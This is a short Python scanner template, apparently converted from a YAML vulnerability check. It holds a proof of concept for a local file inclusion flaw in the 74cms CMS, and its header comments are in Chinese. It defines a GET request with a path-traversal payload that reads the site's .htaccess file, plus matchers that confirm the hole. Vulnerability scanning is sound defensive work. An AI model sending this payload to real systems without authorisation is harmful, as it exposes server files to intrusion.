# -*- coding: utf-8 -*-
# POC: 74cms local_file_include  [severity: medium]
# 源文件: 74cms-local_file_include.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '74cms-local_file_include',
 'info': {'name': '74cms local_file_include',
          'author': 'Str1am',
          'severity': 'medium',
          'description': '导致攻击者可包含文件',
          'reference': 'http://wooyun.org/bugs/wooyun-2014-086882',
          'tags': '74cms,local_file_include'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/index.php?m=&c=M&a=index&type=../.htaccess'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'status', 'status': [200]},
                            {'type': 'word',
                             'words': ['%{REQUEST_FILENAME} !-d'],
                             'part': 'body',
                             'condition': 'and'}]}]}
